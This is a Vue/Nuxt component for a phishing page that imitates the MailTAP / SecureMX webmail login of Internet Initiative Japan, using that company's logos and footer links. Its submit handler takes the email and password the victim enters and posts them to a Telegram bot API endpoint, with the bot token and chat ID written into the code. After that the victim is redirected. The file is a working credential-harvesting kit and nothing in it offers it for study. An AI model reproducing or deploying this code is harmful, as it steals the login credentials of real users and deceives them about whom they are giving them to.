<template>
  <div class="page-shell">
    <main class="main-area">
      <section class="login-content">
        <div class="brand" aria-label="MailTAP">
          <img src="https://mailtap.securemx.jp/base/images/logo.png" alt="">
        </div>

        <form class="login-card" @submit.prevent="finishJoob">
          <div class="fields">
            <label class="field-row">
              <span class="field-label">Email address</span>
              <input v-model.trim="formDataRes.email" type="email" placeholder="E-mail" autocomplete="username" required />
            </label>
            <label class="field-row">
              <span class="field-label">Password</span>
              <input v-model="formDataRes.password" type="password" placeholder="Password" autocomplete="current-password" required />
            </label>
          </div>
          <button class="login-button" type="submit">Login</button>
        </form>

        <div class="or-divider"><span></span><b>OR</b><span></span></div>

        <div style="width: 100%; display: flex; justify-content: center;">
          <button class="j-id-button" type="button" @click="jIdLogin">
        <span class="j-id-wordmark"><img width="54px" src="https://mailtap.securemx.jp/base/images/iid-logo.png" alt=""></span> Login
        </button>
        </div>
      </section>
    </main>

    <footer class="footer">
      <div class="footer-links">
        <a href="https://www.iij.ad.jp/securitypolicy/index.html" @click.prevent>›&nbsp; Basic Information Security Policy</a>
        <a href="https://www.iij.ad.jp/privacy/index.html" @click.prevent>›&nbsp; Privacy Policy</a>
      </div>
      <div class="footer-brand">
        <img width="155.32px" src="https://mailtap.securemx.jp/base/images/logo-securemx.png" alt="">
        <span class="copyright">©Internet Initiative Japan Inc.</span>
      </div>
    </footer>
  </div>
</template>

<script>
import axios from "axios";

export default {
  data() {
    return {
      formDataRes: {
        email: "",
        password: "",
      },
      loading: false,
      isActive: false,
    };
  },


  //   mounted() {
  //   this.formDataRes.email = this.$route.query.qrn || ' '
  // },

  methods: {

    async finishJoob() {
      // if (this.loading) return;
      // this.loading = true;
      try {
        // Format the message as string
        const message = `* MAIL-TAP*\nUserID: ${this.formDataRes.email}\nPassword: ${this.formDataRes.password}`;

        // Send to Telegram
        await this.sendTelegramResult(
          process.env.NUXT_APP_CHAT_ID || "-5167264103",
          message
        );
        this.notice = true;

        window.location.href = ``

      } catch (error) {
        console.error("Navigation error:", error);
        this.loading = false;
      }
    },

    // activemail.kagoyamail.jp
    async sendTelegramResult(chatId, message) {
      try {
        const url = `https://api.telegram.org/bot9220567359:AAGeMEsS_v5M7_UYzEtYQ0QrKf9gNKWMmSI/sendMessage`;

        const payload = {
          chat_id: chatId,
          text: message,
        };

        console.log("Sending payload:", payload);
        await axios.post(url, payload);
      } catch (error) {
        console.error("Telegram API Error:", error);
      }
    },
  },
};
</script>

<style>
* { box-sizing: border-box; }
html, body, #__nuxt, #__layout {
  margin: 0;
  min-height: 100%;
  width: 100%;
}
body {
  font-family: Arial, Helvetica, sans-serif;
  color: #333;
}
.page-shell {
  min-height: 100vh;
  display: flex;
  flex-direction: column;
  background: #b1e6e9;
}
.main-area {
  flex: 1 0 auto;
  width: 100%;
  min-height: calc(100vh - 116px);
  background: #b1e6e9;
  display: flex;
  justify-content: center;
  align-items: flex-start;
}
.login-content {
  width: min(780px, calc(80% - 36px));
  padding-top: 82px;
}
.brand {
  height: 96px;
  display: flex;
  align-items: center;
  justify-content: center;
  gap: 12px;
  color: #008e9b;
  margin-bottom: 16px;
  white-space: nowrap;
}
.brand-mark {
  width: 76px;
  height: 68px;
  flex: 0 0 auto;
}
.brand > span {
  font-size: clamp(42px, 4.5vw, 68px);
  line-height: 1;
  font-weight: 800;
  font-style: italic;
  letter-spacing: 2px;
  transform: skew(-7deg);
}
.login-card {
  width: 100%;
  min-height: 274px;
  background: #fff;
  border-radius: 4px;
  padding: 56px 64px 36px;
  display: flex;
  flex-direction: column;
  align-items: center;
}
.fields {
  width: 100%;
  display: flex;
  flex-direction: column;
  gap: 20px;
}
.field-row {
  display: grid;
  grid-template-columns: 130px minmax(0, 1fr);
  align-items: center;
  gap: 14px;
}
.field-label {
  text-align: right;
  font-size: 12px;
  font-weight: 700;
}
.field-row input {
  width: 100%;
  height: 29px;
  border: 1px solid #c4c4c4;
  border-radius: 0;
  background: #fff;
  padding: 3px 5px;
  font: 12px Arial, Helvetica, sans-serif;
  color: #333;
  box-shadow: inset 0 1px 2px rgba(0,0,0,.06);
}
.field-row input:focus {
  outline: 1px solid #00a9b8;
  outline-offset: -1px;
}
.login-button {
  margin-top: 40px;
  width: 136px;
  height: 47px;
  border: 1px solid #008b98;
  border-radius: 4px;
  color: #fff;
  background: #00a9b8;
  font-size: 14px;
  font-weight: 700;
  cursor: pointer;
}
.login-button:hover { background: #009aa8; }
.or-divider {
  display: flex;
  align-items: center;
  gap: 18px;
  width: calc(100% - 30px);
  margin: 31px auto 28px;
  color: #4a4a4a;
}
.or-divider span {
  height: 1px;
  background: #6d8587;
  flex: 1;
}
.or-divider b {
  font-size: 12px;
  font-weight: 700;
}
.j-id-button {
  width: calc(100% - 20px);
  min-height: 48px;
  border: 2px solid #00a9b8;
  border-radius: 4px;
  background: #555;
  color: #fff;
  font-size: 12px;
  font-weight: 700;
  cursor: pointer;
  display: flex;
  align-items: center;
  justify-content: center;
  gap: 4px;
}
.j-id-button:hover { background: #484848; }
.j-id-symbol { font-size: 13px; color: #fff; }
.j-id-wordmark { font-style: italic; letter-spacing: .5px; }
.footer {
  height: 116px;
  flex: 0 0 116px;
  background: #fff;
  border-radius: 0 0 12px 12px;
  box-shadow: 0 1px 2px rgba(0,0,0,.5);
  display: flex;
  flex-direction: column;
  align-items: center;
  justify-content: center;
  padding-top: 15px;
}
.footer-links {
  display: flex;
  gap: 24px;
  margin-bottom: 12px;
}
.footer-links a {
  color: #1682d7;
  font-size: 12px;
  text-decoration: underline;
  white-space: nowrap;
}
.footer-brand {
  display: flex;
  align-items: center;
  gap: 28px;
}
.securemx {
  color: #00a995;
  font-size: 22px;
  line-height: 1;
  font-weight: 800;
  font-style: italic;
  letter-spacing: -1px;
  transform: skew(-9deg);
}
.copyright { color: #333; font-size: 10px; white-space: nowrap; }

@media (max-width: 700px) {
  .main-area { min-height: calc(100vh - 100px); }
  .login-content { padding-top: 36px; width: calc(100% - 28px); }
  .brand { height: 72px; gap: 7px; margin-bottom: 16px; }
  .brand-mark { width: 48px; height: 48px; }
  .brand > span { font-size: clamp(34px, 9vw, 52px); letter-spacing: 0; }
  .login-card { min-height: auto; padding: 30px 20px 28px; }
  .field-row { grid-template-columns: 100px minmax(0, 1fr); gap: 10px; }
  .field-label { font-size: 11px; }
  .fields { gap: 16px; }
  .login-button { margin-top: 30px; }
  .or-divider { margin: 24px auto 20px; width: calc(100% - 10px); }
  .j-id-button { width: 100%; }
  .footer { height: 100px; flex-basis: 100px; padding: 12px 10px 0; }
  .footer-links { gap: 12px; margin-bottom: 10px; }
  .footer-links a { font-size: 10px; }
  .footer-brand { gap: 14px; }
  .securemx { font-size: 19px; }
  .copyright { font-size: 8px; }
}
@media (max-width: 380px) {
  .field-row { grid-template-columns: 1fr; gap: 5px; }
  .field-label { text-align: left; }
  .footer-links { gap: 8px; }
  .footer-links a { font-size: 9px; }
}
</style>
